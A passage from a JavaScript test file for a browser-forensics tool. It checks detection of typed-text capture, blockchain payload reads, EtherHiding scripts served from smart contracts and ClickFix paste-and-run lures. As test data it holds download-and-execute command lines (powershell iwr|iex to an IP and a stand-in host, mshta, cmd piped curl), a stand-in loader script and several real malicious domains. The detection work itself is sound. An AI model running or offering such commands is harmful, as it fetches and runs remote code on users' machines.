    assert.equal(a.pc[0].where, 'request body'); assert.equal(a.pc[0].encoding, 'snappy-compressed'); assert.equal(a.ob.length, 1); assert.equal(a.ob[0].weight, 'notable'); assert.match(a.ob[0].title, /^Data whose fields are page element names \(/); assert.match(a.ob[0].detail, /set apart by control characters|each a whole string/); assert.match(a.ob[0].detail, /the format itself was not identified/); }
  assert.equal(run(tree(['div', 'span', 'li'], 400)).pc.length, 0, 'three element names only: not a page tree'); assert.equal(run(tree(NAMES, 40) + ' '.repeat(3000)).pc.length, 0, 'forty nodes: fewer than 150 fields');
  assert.equal(run(JSON.stringify({ events: Array.from({ length: 400 }, (x, i) => ({ type: 'click', target: NAMES[i % NAMES.length], text: 'Account line ' + i })) })).pc.length, 0, 'names inside JSON text are not fields set apart by control characters'); }
console.log('case-model page tree with separated fields ok');
// How many states of a field a host got. Text sent while it is typed was reported by the requests that carried it ("1
// request(s) carried the text"); one session-recording upload can hold the field as it was after every keystroke (on wayfair.com one
// upload to ingest.quantummetric.com held 16 of the 18 states of the search box), and a suggestions service gets a request for each.
// The states the field went through (each input event's value, 3 characters and more) are now looked for in what went to that host,
// each where it is not followed by the next character typed, and the report says how many were found, in how many payloads.
{ const t0 = Date.UTC(2026, 11, 8, 18, 0, 0); const iso = (ms) => new Date(t0 + ms).toISOString(); const Q = 'Fwr test query 7Q2'; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) }]; let n = 0;
  const input = (v, ms) => evs.push({ event_id: 'I' + (++n), type: 'input', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: 'https://shop.example/', is_trusted: true, target: { tag: 'INPUT', accessible_name: 'Search' }, field: { name: 'q', type: 'search', sensitive: false, value: v, value_length: v.length } });
  const req = (host, rest, body, ms) => evs.push({ event_id: 'R' + (++n), type: 'network-request', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: 'https://shop.example/', request_id: 'r' + n, method: body ? 'POST' : 'GET', url: 'https://' + host + rest, has_post_data: Boolean(body), post_data: body || undefined });
  const states = []; for (let k = 1; k <= Q.length; k++) { const v = Q.slice(0, k); states.push(v); input(v, 1000 + k * 150); if (k >= 3) req('suggest.other.test', '/complete?q=' + encodeURIComponent(v.toLowerCase()) + '&n=5', null, 1000 + k * 150 + 40); }
  // a correction: one wrong letter, taken back, and the right one
  input(Q + 'x', 5000); input(Q, 5200); input(Q + ' ', 5400);
  // a recording upload that holds every state, in one body; and a host that got the finished text once
  req('replay.other.test', '/rec', JSON.stringify({ events: states.concat([Q + 'x', Q, Q + ' ']).map((v, i) => ({ t: 5, ts: i, text: v })) }), 6000);
  req('final.other.test', '/done', JSON.stringify({ term: Q + ' ', note: 'the fwr is in a sentence here' }), 6100);
  evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'ST' }, events: evs, artifacts: [] }); const es = mm.events || evs; const wt = model.deriveCaptureChannels(mm, es).typed_while_typing; const of = (h) => wt.find((t) => t.host === h); const show = JSON.stringify(wt.map((t) => [t.host, t.count, t.states_sent, t.states, t.shortest_state, t.state_payloads]));
  assert.ok(of('suggest.other.test') && of('suggest.other.test').states_sent === 16 && of('suggest.other.test').states === 18 && of('suggest.other.test').shortest_state === 3 && of('suggest.other.test').state_payloads === 16, 'a suggestions host got sixteen states, one a request, in lower case: ' + show);
  assert.ok(of('replay.other.test') && of('replay.other.test').states_sent === 18 && of('replay.other.test').state_payloads === 1 && of('replay.other.test').count === 1, 'one upload held every state, the corrected one too: ' + show);
  assert.ok(of('final.other.test') && of('final.other.test').states_sent === undefined, 'a host that got the finished text only has no count of states (three letters of it in a sentence are not a state): ' + show);
  const ob = model.deriveObservations(mm, es, model.extractIndicators(mm, es)).filter((o) => o.id === 'typed-text-sent-while-typing'); const od = (h) => (ob.find((o) => o.title.indexOf(h) >= 0) || {}).detail || '';
  assert.match(od('replay.other.test'), /Of the 18 states the field went through as it was typed \(3 characters and more\), 18 were found in one payload sent there, the shortest 3 characters long/); assert.match(od('suggest.other.test'), /16 were found in 16 payloads sent there/); assert.ok(!/states the field went through/.test(od('final.other.test')), od('final.other.test')); }
console.log('case-model states of a typed field found per host ok');
// Data read from a chain without a contract call. eth_call, eth_getStorageAt and eth_getCode were the reads reported; a
// payload can as well be kept in a transaction's input (eth_getTransactionByHash, a block asked for with its transactions), in event
// logs (eth_getLogs), or fetched through a block explorer's REST API (module=proxy&action=eth_..., action=txlist), which is not
// JSON-RPC at all. Those were only listed as "JSON-RPC endpoint used", or not at all.
{ const t0 = Date.UTC(2026, 11, 8, 20, 0, 0); const iso = (ms) => new Date(t0 + ms).toISOString(); let n = 0;
  const post = (host, body, ms) => ({ event_id: 'R' + (++n), type: 'network-request', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: 'https://shop.example/', request_id: 'r' + n, method: 'POST', url: 'https://' + host + '/', has_post_data: true, post_data: JSON.stringify(body) });
  const get = (url, ms) => ({ event_id: 'R' + (++n), type: 'network-request', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: 'https://shop.example/', request_id: 'r' + n, method: 'GET', url });
  const run = (list) => { const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'CD' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const TX = '0x' + 'ab'.repeat(32);
  const a = run([post('rpc.node.test', { jsonrpc: '2.0', id: 1, method: 'eth_getTransactionByHash', params: [TX] }, 1000), post('rpc.node.test', { jsonrpc: '2.0', id: 2, method: 'eth_getLogs', params: [{ address: '0x' + '11'.repeat(20), fromBlock: '0x1', toBlock: 'latest' }] }, 1100),
    post('other.node.test', [{ jsonrpc: '2.0', id: 3, method: 'eth_getBlockByNumber', params: ['latest', true] }, { jsonrpc: '2.0', id: 4, method: 'eth_blockNumber', params: [] }], 1200), get('https://api.explorer.test/api?module=proxy&action=eth_getTransactionByHash&txhash=' + TX + '&apikey=x', 1300), get('https://api.explorer.test/v2/api?chainid=56&module=account&action=txlist&address=0x' + '22'.repeat(20), 1400)]);
  const o = a.filter((x) => x.id === 'chain-data-read'); assert.equal(o.length, 1, JSON.stringify(a.map((x) => x.id))); assert.equal(o[0].weight, 'notable');
  assert.match(o[0].title, /^Page read transaction data, event logs and a block with its transactions from a chain \(5 requests\)$/); assert.match(o[0].detail, /eth_getTransactionByHash/); assert.match(o[0].detail, /eth_getLogs/); assert.match(o[0].detail, /eth_getBlockByNumber/); assert.match(o[0].detail, /rpc\.node\.test/); assert.match(o[0].detail, /a block explorer.s API on api\.explorer\.test \(eth_getTransactionByHash, txlist\)/); assert.match(o[0].detail, /not a contract call/);
  const none = run([post('rpc.node.test', { jsonrpc: '2.0', id: 1, method: 'eth_blockNumber', params: [] }, 1000), post('rpc.node.test', { jsonrpc: '2.0', id: 2, method: 'eth_getBlockByNumber', params: ['latest', false] }, 1100), post('rpc.node.test', { jsonrpc: '2.0', id: 3, method: 'eth_chainId', params: [] }, 1200), get('https://shop.example/api?module=cart&action=list', 1300)]);
  assert.equal(none.filter((x) => x.id === 'chain-data-read').length, 0, 'the block number, a block without its transactions and a shop\'s own api are not such reads');
  const both = run([post('rpc.node.test', { jsonrpc: '2.0', id: 1, method: 'eth_call', params: [{ to: '0x' + '33'.repeat(20), data: '0x12345678' }, 'latest'] }, 1000), post('rpc.node.test', { jsonrpc: '2.0', id: 2, method: 'eth_getTransactionReceipt', params: [TX] }, 1100)]);
  assert.ok(both.some((x) => x.id === 'contract-read-eth-call') && both.some((x) => x.id === 'chain-data-read' && /^Page read transaction data from a chain \(1 request\)$/.test(x.title)), 'a contract call and a transaction read are each reported: ' + JSON.stringify(both.filter((x) => /read/.test(x.id)).map((x) => x.title))); }
console.log('case-model chain data read without a contract call ok');
// What a contract read returned, as a fact of the case. On 24 live EtherHiding sites the read itself was reported, and what
// came back was only "in the HTTP view": the next-stage address (navyseals.com and thevona.com both got https://browse-gh-codes.beer
// from one contract), two addresses with a semicolon between them, or the loader script itself in base64 (16,380 characters from a
// BNB test-network contract). The result is now decoded when the response body is captured (contract-read-result) and reported.
{ const abi = (buf) => { const len = buf.length.toString(16).padStart(64, '0'); const data = buf.toString('hex').padEnd(Math.ceil(buf.length / 32) * 64, '0'); return '0x' + '20'.padStart(64, '0') + len + data; }; const rpc = (hex, id) => JSON.stringify({ jsonrpc: '2.0', id: id || 1, result: hex });
  const F = model.contractResultFacts; const one = (text) => F(rpc(abi(Buffer.from(text))))[0];
  const a = one('https://browse-gh-codes.beer'); assert.equal(a.kind, 'address'); assert.deepEqual(a.addresses, ['https://browse-gh-codes.beer']); assert.equal(a.length, 28); assert.deepEqual(a.layers, ['ABI string']);
  const two = one('https://fcdnbovres.cc;https://fudcomcheck.art'); assert.equal(two.kind, 'address'); assert.deepEqual(two.addresses, ['https://fcdnbovres.cc', 'https://fudcomcheck.art']);
  assert.deepEqual(one('sparkling-recipe-0536.fidelionigovan.workers.dev').addresses, ['sparkling-recipe-0536.fidelionigovan.workers.dev'], 'a host with no scheme');
  const code = ';(function () {\n  try {\n    if (window.__STAGE2_LOADER_STARTED__) return; window.__STAGE2_LOADER_STARTED__ = true;\n    var s = document.createElement("script"); s.src = "https://next.stage.test/a.js"; document.head.appendChild(s);\n    function go() { return fetch("https://next.stage.test/b").then(function (r) { return r.text(); }); }\n  } catch (e) {}\n})();';
  const sc = one(Buffer.from(code).toString('base64')); assert.equal(sc.kind, 'script'); assert.deepEqual(sc.layers, ['ABI string', 'base64']); assert.ok(sc.preview.indexOf(';(function () {') === 0 && sc.preview.length <= 300); assert.equal(sc.decoded_length, code.length);
  const plain = one(code); assert.equal(plain.kind, 'script', 'script source as it is');
  const op = F(rpc(abi(require('node:crypto').randomBytes(1200))))[0]; assert.equal(op.kind, 'opaque'); assert.equal(op.length, 1200); assert.equal(op.preview, undefined);
  assert.equal(one('W6ofcSLrsDkBUb1c1Su4L5pYrgRc4Q31k_wgohKZPIVp0aRCEILWWOM0iCf6BpMBKTWJ4z').kind, 'text', 'a token is neither an address nor script'); assert.equal(one('USD Coin').kind, 'text');
  assert.deepEqual(F(rpc('0x' + '00'.repeat(31) + '01')), [], 'a number is not a payload'); assert.deepEqual(F('{"jsonrpc":"2.0","id":1,"error":{"code":-32000,"message":"historical state"}}'), []); assert.deepEqual(F('not json'), []);
  assert.equal(F(JSON.stringify([{ jsonrpc: '2.0', id: 1, result: abi(Buffer.from('https://a.example')) }, { jsonrpc: '2.0', id: 2, result: abi(Buffer.from('https://b.example')) }])).length, 2, 'a batch gives one for each result');
  // the observations
  const t0 = Date.UTC(2026, 11, 8, 23, 0, 0); const iso = (ms) => new Date(t0 + ms).toISOString(); const u = 'https://shop.example/';
  const call = (id, ms, host) => ({ event_id: id, type: 'network-request', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: u, request_id: id, method: 'POST', url: 'https://' + host + '/', has_post_data: true, post_data: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'eth_call', params: [{ to: '0x' + 'b6'.repeat(20), data: '0xb68d1809' }, 'latest'] }) });
  const res = (id, ms, host, fact) => Object.assign({ event_id: id + '-res', type: 'contract-read-result', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: u, request_id: id, url: 'https://' + host + '/', rpc_host: host, derived: true }, fact);
  const get = (id, ms, url, kind) => ({ event_id: id, type: 'network-request', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: u, request_id: id, method: 'GET', url, resource_type: kind || 'Fetch' });
  const obs = (list) => { const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'CR' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const o1 = obs([call('q1', 1000, 'node.test'), get('g1', 1050, 'https://fcdnbovres.cc/embed.js', 'Script'), res('q1', 1100, 'node.test', two), get('g2', 2100, 'https://fcdnbovres.cc/api/s/on'), get('g0', 500, 'https://fcdnbovres.cc/before-the-read')].sort((x, y) => Date.parse(x.timestamp_utc) - Date.parse(y.timestamp_utc))).filter((x) => x.id === 'contract-read-returned-address'); // the script request is journaled before the result event; a request made before the read is not counted
  assert.equal(o1.length, 1); assert.equal(o1[0].weight, 'high'); assert.match(o1[0].title, /^Smart contract returned 2 addresses: https:\/\/fcdnbovres\.cc, https:\/\/fudcomcheck\.art$/); assert.match(o1[0].detail, /fcdnbovres\.cc: 2 requests to it followed, 1 of them for a script or a document/); { const meta = obs([call('q1', 1000, 'node.test'), res('q1', 1100, 'node.test', a), get('g1', 2000, 'https://browse-gh-codes.beer/meta.json')]).filter((x) => x.id === 'contract-read-returned-address'); assert.ok(meta.length === 1 && meta[0].weight === 'notable' && /1 request to it followed\./.test(meta[0].detail), 'an address that was only fetched as data is notable: ' + JSON.stringify(meta.map((x) => [x.weight, x.detail]))); } assert.match(o1[0].detail, /fudcomcheck\.art: no request to it was recorded/); assert.match(o1[0].detail, /through node\.test/);
  const o2 = obs([call('q1', 1000, 'node.test'), res('q1', 1100, 'node.test', a)]).filter((x) => x.id === 'contract-read-returned-address'); assert.ok(o2.length === 1 && o2[0].weight === 'notable' && /^Smart contract returned an address: https:\/\/browse-gh-codes\.beer$/.test(o2[0].title), 'an address that was not requested afterwards is notable');
  const o3 = obs([call('q1', 1000, 'node.test'), res('q1', 1100, 'node.test', sc), call('q2', 1200, 'other.node.test'), res('q2', 1300, 'other.node.test', sc)]).filter((x) => x.id === 'contract-read-returned-script'); assert.ok(o3.length === 1 && o3[0].weight === 'high' && /^Smart contract returned script source \(\d+ characters\)$/.test(o3[0].title) && /base64/.test(o3[0].detail) && /not whether the page ran it/.test(o3[0].detail) && /2 reads/.test(o3[0].detail), JSON.stringify(o3.map((x) => [x.weight, x.title, x.detail])));
  const o4 = obs([call('q1', 1000, 'node.test'), res('q1', 1100, 'node.test', op)]); assert.ok(o4.some((x) => x.id === 'contract-read-returned-opaque' && x.weight === 'info' && /1200 bytes/.test(x.title)), JSON.stringify(o4.map((x) => x.id)));
  assert.ok(!obs([call('q1', 1000, 'node.test'), res('q1', 1100, 'node.test', one('USD Coin'))]).some((x) => /^contract-read-returned/.test(x.id)), 'a short text (a token name) gives no observation of its own'); }
console.log('case-model what a contract read returned ok');
// Code a page built and ran at run time (code-run-from-string, from the browser's debugger interface), and what the case
// says of it: that a script a contract returned was run (the same hash), that such code holds ClickFix steps, and how much there was
{ const t0 = Date.UTC(2026, 11, 9, 1, 0, 0); const iso = (ms) => new Date(t0 + ms).toISOString(); const u = 'https://shop.example/'; const SHA = 'ab'.repeat(32);
  const res = (extra) => Object.assign({ event_id: 'CR', type: 'contract-read-result', timestamp_utc: iso(1100), tab_id: 'TAB-1', page_url: u, request_id: 'q1', url: 'https://node.test/', rpc_host: 'node.test', kind: 'script', length: 16380, layers: ['ABI string', 'base64'], decoded_length: 12282, decoded_sha256: SHA, preview: ';(function () { try { if (window.__STAGE2_LOADER_STARTED__) return;', derived: true }, extra || {});
  const run = (id, ms, extra) => Object.assign({ event_id: id, type: 'code-run-from-string', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: u, source_id: 'cdp.debugger', length: 12282, sha256: SHA, artifact_id: 'A-' + id, starts_with: ';(function () { try { if (window.__STAGE2_LOADER_STARTED__) return;', caller: { url: 'https://shop.example/wp-content/themes/x/css.js', function_name: '', line: 3, column: 120 } }, extra || {});
  const obs = (list) => { const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'RC' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const a = obs([res(), run('X1', 1200)]); const ran = a.filter((o) => o.id === 'contract-script-run'); assert.equal(ran.length, 1); assert.equal(ran[0].weight, 'high'); assert.match(ran[0].title, /^The script a smart contract returned was run by the page \(12282 characters\)$/); assert.match(ran[0].detail, /same SHA-256/); assert.match(ran[0].detail, /css\.js/); assert.match(ran[0].detail, /node\.test/);
  const near = obs([res({ decoded_sha256: 'cd'.repeat(32) }), run('X1', 1200, { length: 12290 })]).filter((o) => o.id === 'contract-script-run'); assert.ok(near.length === 1 && /^Code that begins as the script a smart contract returned was run by the page$/.test(near[0].title) && /12282 and 12290 characters/.test(near[0].detail), 'not the same hash, the same beginning: said as that: ' + JSON.stringify(near.map((o) => [o.title, o.detail])));
  assert.equal(obs([res(), run('X1', 1200, { sha256: 'ef'.repeat(32), starts_with: 'var other = 1; function f() { return other; }' })]).filter((o) => o.id === 'contract-script-run').length, 0, 'other code is not the returned script');
  const steps = obs([run('X2', 1300, { sha256: '12'.repeat(32), clickfix_instructions: 'Press and hold the Windows key + R 2. press Ctrl + V', clipboard_write_in_code: true })]).filter((o) => o.id === 'clickfix-instructions-in-run-code'); assert.ok(steps.length === 1 && steps[0].weight === 'high' && /the same code writes to the clipboard/.test(steps[0].detail) && /Windows key \+ R/.test(steps[0].detail), JSON.stringify(steps));
  const many = obs([run('Y1', 1000, { sha256: '01'.repeat(32), length: 400, starts_with: 'var a = 1;' }), run('Y2', 1100, { sha256: '02'.repeat(32), length: 9000, starts_with: 'var b = 2;', caller: { url: 'https://cdn.other.test/lib.js', line: 1, column: 5 } })]).filter((o) => o.id === 'code-run-from-string'); assert.ok(many.length === 1 && many[0].weight === 'info' && /^The page built and ran 2 pieces of code at run time \(the largest 9000 characters\)$/.test(many[0].title) && /cdn\.other\.test/.test(many[0].detail) && /shop\.example/.test(many[0].detail), JSON.stringify(many.map((o) => [o.weight, o.title, o.detail]))); }
console.log('case-model code built and run at run time ok');
// The contract-read line did not say which code on the site made the first
// call, and the line on the script a contract returned said "its source is kept as an artifact" without its hash or artifact, and
// "kept as an artifact (not kept: ...)" when it was not kept. The first call's initiator (script address, line, column, function) and
// the kept source's SHA-256 and artifact are now said; a source not kept is said not to be kept.
{ const t0 = Date.UTC(2026, 11, 13, 8, 15, 28); const iso = (ms) => new Date(t0 + ms).toISOString(); const u = 'https://shop.example/'; const SHA = 'd5'.repeat(32);
  const call = (id, ms, frame) => ({ event_id: id, type: 'network-request', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: u, request_id: id, method: 'POST', url: 'https://node.test/', has_post_data: true, post_data: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'eth_call', params: [{ to: '0x' + 'b6'.repeat(20), data: '0xb68d1809' }, 'latest'] }), initiator: { type: 'script', stack: { callFrames: [frame] } } });
  const obs = (list) => { const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'RC8' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const nameless = obs([call('q1', 3990, { functionName: 'load_', lineNumber: 379, columnNumber: 39, url: '', scriptId: '17' }), call('q2', 11160, { functionName: '_try', lineNumber: 20, columnNumber: 19, url: '', scriptId: '40' })]).find((o) => o.id === 'contract-read-eth-call');
  assert.ok(nameless && /The first call \(\+00:03\.990\) was made by function load_ at line 380, column 40, in code the browser gave no script address/.test(nameless.detail), 'the first call names its code: ' + (nameless && nameless.detail));
  const named = obs([call('q1', 2000, { functionName: '', lineNumber: 2, columnNumber: 7, url: 'https://shop.example/wp-content/themes/x/css.js?ver=6.4', scriptId: '9' })]).find((o) => o.id === 'contract-read-eth-call');
  assert.ok(named && /The first call \(\+00:02\.000\) was made by https:\/\/shop\.example\/wp-content\/themes\/x\/css\.js at line 3, column 8\./.test(named.detail), 'a script with an address is named by it: ' + (named && named.detail));
  // as journaled: the decoded JSON-RPC message (a derived protocol-message) is what the contract read points at; it names its request by raw_event_id
  const raw = call('q1', 3990, { functionName: 'load_', lineNumber: 379, columnNumber: 39, url: '', scriptId: '17' }); const pm = { event_id: 'PM1', type: 'protocol-message', timestamp_utc: iso(3991), tab_id: 'TAB-1', page_url: u, request_id: 'q1', url: 'https://node.test/', derived: true, raw_event_id: 'q1', protocol: 'json-rpc', decoder: 'jsonrpc', message_kind: 'request', message_id: 1, method: 'eth_call', chain_family: 'evm', direction: 'request', params: [{ to: '0x' + 'b6'.repeat(20), data: '0xb68d1809' }, 'latest'] };
  const viaPm = obs([raw, pm]).find((o) => o.id === 'contract-read-eth-call'); assert.ok(viaPm && /The first call \(\+00:03\.99\d\) was made by function load_ at line 380/.test(viaPm.detail), 'through the decoded message: ' + (viaPm && viaPm.detail));
  const bare = obs([Object.assign(call('q1', 2000, {}), { initiator: { type: 'other' } })]).find((o) => o.id === 'contract-read-eth-call');
  assert.ok(bare && !/The first call/.test(bare.detail), 'no stack, nothing said: ' + (bare && bare.detail));
  const res = { event_id: 'CR', type: 'contract-read-result', timestamp_utc: iso(11170), tab_id: 'TAB-1', page_url: u, request_id: 'q2', url: 'https://node.test/', rpc_host: 'node.test', kind: 'script', length: 4200, layers: ['ABI string', 'base64'], decoded_length: 3041, decoded_sha256: SHA, preview: '(function() { async function load_(address) { var abiWord = function(buf, at) {', derived: true };
  const run = (extra) => Object.assign({ event_id: 'X1', type: 'code-run-from-string', timestamp_utc: iso(11180), tab_id: 'TAB-1', page_url: u, source_id: 'cdp.debugger', length: 3041, sha256: SHA, artifact_id: 'RC8-A000093', starts_with: '(function() { async function load_(address) { var abiWord = function(buf, at) {', caller: { url: '', line: 0, column: 0 } }, extra || {});
  const kept = obs([res, run()]).find((o) => o.id === 'contract-script-run');
  assert.ok(kept && new RegExp('its source is kept as artifact RC8-A000093, SHA-256 ' + SHA).test(kept.detail), 'the kept source is named with its hash: ' + (kept && kept.detail));
  const gone = obs([res, run({ artifact_id: undefined, source_withheld: 'larger than the source limit' })]).find((o) => o.id === 'contract-script-run');
  assert.ok(gone && /its source was not kept \(larger than the source limit\)/.test(gone.detail) && !/kept as an artifact/.test(gone.detail), 'a source not kept is not said to be kept: ' + (gone && gone.detail)); }
console.log('case-model the code behind a contract read, and the kept source named ok');
// A contract that returns a command line (the staged command itself kept on a chain), and a contract answer that arrives
// in a WebSocket frame: answers were decoded in HTTP response bodies only, with no finding for a command
{ const abi = (buf) => '0x' + '20'.padStart(64, '0') + buf.length.toString(16).padStart(64, '0') + buf.toString('hex').padEnd(Math.ceil(buf.length / 32) * 64, '0'); const F = model.contractResultFacts; const rpc = (text, id) => JSON.stringify({ jsonrpc: '2.0', id: id || 9, result: abi(Buffer.from(text)) });
  const CMD = 'powershell -w hidden -nop -c "iwr http://198.51.100.7/x.ps1 | iex"'; const c1 = F(rpc(Buffer.from(CMD).toString('base64')))[0]; assert.equal(c1.kind, 'command'); assert.deepEqual(c1.layers, ['ABI string', 'base64']); assert.equal(c1.preview, CMD);
  assert.equal(F(rpc('mshta https://files.example.test/a.hta'))[0].kind, 'command'); assert.equal(F(rpc('cmd /c curl -s https://files.example.test/a | cmd'))[0].kind, 'command');
  assert.equal(F(rpc('https://files.example.test/powershell-guide'))[0].kind, 'address', 'an address with such a word in it is an address'); assert.equal(F(rpc('USD Coin'))[0].kind, 'text'); assert.equal(F(rpc('Terminal services token for the shell of the app'))[0].kind, 'text', 'words about shells are not a command');
  const t0 = Date.UTC(2026, 11, 9, 3, 0, 0); const iso = (ms) => new Date(t0 + ms).toISOString(); const u = 'https://shop.example/';
  const open = { event_id: 'W0', type: 'websocket-open', timestamp_utc: iso(900), tab_id: 'TAB-1', page_url: u, request_id: 'ws1', url: 'wss://node.other.test/rpc' };
  const sent = { event_id: 'W1', type: 'websocket-frame-sent', timestamp_utc: iso(1000), tab_id: 'TAB-1', page_url: u, request_id: 'ws1', opcode: 1, payload: JSON.stringify({ jsonrpc: '2.0', id: 9, method: 'eth_call', params: [{ to: '0x' + '46'.repeat(20), data: '0x6d4ce63c' }, 'latest'] }) };
  const got = (text) => ({ event_id: 'W2', type: 'websocket-frame-received', timestamp_utc: iso(1100), tab_id: 'TAB-1', page_url: u, request_id: 'ws1', opcode: 1, payload: rpc(text) });
  const clip = { event_id: 'C1', type: 'clipboard-write-attempt', timestamp_utc: iso(5000), tab_id: 'TAB-1', page_url: u, content_text: CMD, content_length: CMD.length };
  const obs = (list) => { const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; }); const mm = model.buildCaseModel({ manifest: { case_id: 'WC' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const a = obs([open, sent, got(Buffer.from(CMD).toString('base64'))]).filter((o) => o.id === 'contract-read-returned-command'); assert.equal(a.length, 1, 'an answer in a socket frame is decoded too'); assert.equal(a[0].weight, 'high'); assert.match(a[0].title, /^Smart contract returned a command line \(\d+ characters\)$/); assert.match(a[0].detail, /powershell -w hidden/); assert.match(a[0].detail, /node\.other\.test/); assert.match(a[0].detail, /in a WebSocket frame/); assert.ok(!/written to the clipboard/.test(a[0].detail));
  const b = obs([open, sent, got(Buffer.from(CMD).toString('base64')), clip]).filter((o) => o.id === 'contract-read-returned-command'); assert.ok(b.length === 1 && /The same text was then written to the clipboard by the page/.test(b[0].detail), 'the returned command and the clipboard write are tied by their text: ' + (b[0] && b[0].detail));
  const c = obs([open, sent, got('https://next.stage.test'), { event_id: 'G', type: 'network-request', timestamp_utc: iso(1500), tab_id: 'TAB-1', page_url: u, request_id: 'g', method: 'GET', url: 'https://next.stage.test/embed.js', resource_type: 'Script' }]).filter((o) => o.id === 'contract-read-returned-address'); assert.ok(c.length === 1 && c[0].weight === 'high' && /in a WebSocket frame/.test(c[0].detail), 'an address returned in a frame: ' + JSON.stringify(c.map((o) => [o.weight, o.detail])));
  assert.equal(obs([open, sent, { event_id: 'W2', type: 'websocket-frame-received', timestamp_utc: iso(1100), tab_id: 'TAB-1', page_url: u, request_id: 'ws1', opcode: 1, payload: JSON.stringify({ jsonrpc: '2.0', id: 9, result: '0x10' }) }]).filter((o) => /^contract-read-returned/.test(o.id)).length, 0, 'a number in a frame is nothing'); }
console.log('case-model command returned by a contract, and answers in socket frames ok');

// The summary line of the report and the viewer ("patterns matched") names the patterns a case earned, from a table of
// finding ids. The findings added were never put in that table, so a recording of a live EtherHiding page said
// "7 observations: 5 high attention" and named only "contract read": the address, script or command a contract returned, the script
// being run, the paste-and-run steps found in the markup or in run-time code and the chain data read had no name there. Five older
// findings that can ask for high attention had none either. Also, the wording finding "ClickFix instructions" was named "clipboard
// command", though it says itself when no clipboard write was recorded.
{ const tagsOf = (id, weight) => model.verdictOf([{ id: id, weight: weight || 'high', title: id, event_indexes: [] }]).tags.map((t) => t.label);
  const want = { 'clickfix-instructions-in-markup': 'paste-and-run steps', 'clickfix-instructions-in-run-code': 'paste-and-run steps', 'clickfix-instructions': 'paste-and-run steps', 'clipboard-command-like': 'clipboard command',
    'contract-read-returned-address': 'address from a contract', 'contract-read-returned-script': 'script from a contract', 'contract-script-run': 'script from a contract', 'contract-read-returned-command': 'command from a contract', 'chain-data-read': 'chain data read',
    'fake-cloudflare-page': 'Cloudflare-check wording', 'code-boxes-sent': 'entered code sent to another site', 'keypad-code-sent': 'entered code sent to another site', 'typed-text-sent-in-pieces': 'typed text sent while typing', 'typed-text-encrypted-sent': 'typed text encrypted and sent',
    'clipboard-text-sent': 'clipboard text sent', 'passkey-origin-mismatch': 'passkey origin mismatch', 'script-over-websocket': 'script over a WebSocket', 'doh-resolver-used': 'names resolved over HTTPS', 'credential-input': 'credential-like input', 'external-scheme': 'outside-program link',
    'websocket-on-impersonating-page': 'brand sign-in on another host', 'brand-name-in-host': 'brand name in the address' };
  Object.keys(want).forEach((id) => assert.deepEqual(tagsOf(id), [want[id]], id + ' is named in the summary: ' + JSON.stringify(tagsOf(id))));
  assert.deepEqual(tagsOf('contract-read-returned-script', 'info'), [], 'a finding that is only information earns no name');
  assert.deepEqual(tagsOf('contract-read-returned-opaque'), [], 'nor does a finding that is never more than information');
  // every finding the case model can give high attention to has a name: read from the source, so a finding added later cannot be left out
  const BS = String.fromCharCode(92); const src = require('node:fs').readFileSync(require('node:path').join(__dirname, '..', 'lib', 'case-model.js'), 'utf8'); const re = new RegExp(BS + 'badd' + BS + '(' + BS + 's*((?:[A-Za-z_.]+' + BS + 's*' + BS + '?' + BS + 's*)?' + "'[a-z0-9-]+'(?:" + BS + 's*:' + BS + "s*'[a-z0-9-]+')?(?:" + BS + 's*' + BS + '+' + BS + 's*[A-Za-z_.]+)?)' + BS + 's*,' + BS + 's*([^;]{0,140}?),' + BS + "s*(?:'|[a-zA-Z_(])", 'g');
  const high = {}; let mm; while ((mm = re.exec(src))) { if (!/'high'|^weight$/.test(mm[2].trim())) continue; mm[1].match(/'([a-z0-9-]+)'/g).forEach((x) => { const id = x.replace(/'/g, ''); high[id + (/-$/.test(id) ? 'solana' : '')] = true; }); }
  assert.ok(Object.keys(high).length >= 28, 'the findings that can be high were read from the source: ' + Object.keys(high).length);
  const unnamed = Object.keys(high).filter((id) => !tagsOf(id).length); assert.deepEqual(unnamed, [], 'findings that can ask for high attention and have no name in the summary: ' + unnamed.join(', '));
  // the case: a contract that answers with a command the page puts on the clipboard
  const iso = (ms) => new Date(Date.UTC(2026, 11, 8, 9, 0, 0) + ms).toISOString(); const u = 'https://shop.example.test/'; const CMD = 'powershell -w hidden -c "iwr https://dl.other.test/a.ps1 | iex"';
